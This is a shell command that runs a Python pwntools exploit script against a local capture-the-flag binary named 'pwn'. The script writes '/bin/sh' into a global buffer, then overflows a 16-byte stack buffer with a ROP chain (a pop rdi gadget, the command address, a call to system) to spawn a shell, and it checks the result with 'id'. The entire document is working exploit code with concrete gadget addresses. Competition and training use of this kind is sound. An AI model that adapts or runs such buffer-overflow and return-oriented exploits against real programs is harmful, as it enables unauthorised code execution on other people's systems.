cd /home/kali/ctf/final2
python3 <<'PYEOF'
from pwn import *
context(arch='amd64', os='linux', log_level='info')

elf = ELF('./pwn')

POP_RDI  = 0x400823   # pop rdi ; ret  (tail of __libc_csu_init, 0x400822+1)
CALL_SYS = 0x4006f4   # valuable(): "call system" (real call -> keeps stack aligned)
COMMAND  = 0x601079   # global 'command' (bss), scanf "%s" writes here

io = process('./pwn')

# Stage 1 (scanf "%s"): plant "/bin/sh" into global 'command'.
# Stage 2 (read 0x30 into 16-byte buf): overflow -> ret2libc system("/bin/sh")
payload = b'A'*16 + b'B'*8 + p64(POP_RDI) + p64(COMMAND) + p64(CALL_SYS)
assert len(payload) == 0x30, hex(len(payload))

# one-shot send: scanf consumes "/bin/sh\n", read consumes the 48-byte payload
io.send(b'/bin/sh\n' + payload)
import time; time.sleep(0.4)
io.sendline(b'id')
io.sendline(b'echo PWNED_$(id -u)')
time.sleep(0.4)
print(io.recvall(timeout=2).decode(errors='replace'))
PYEOF
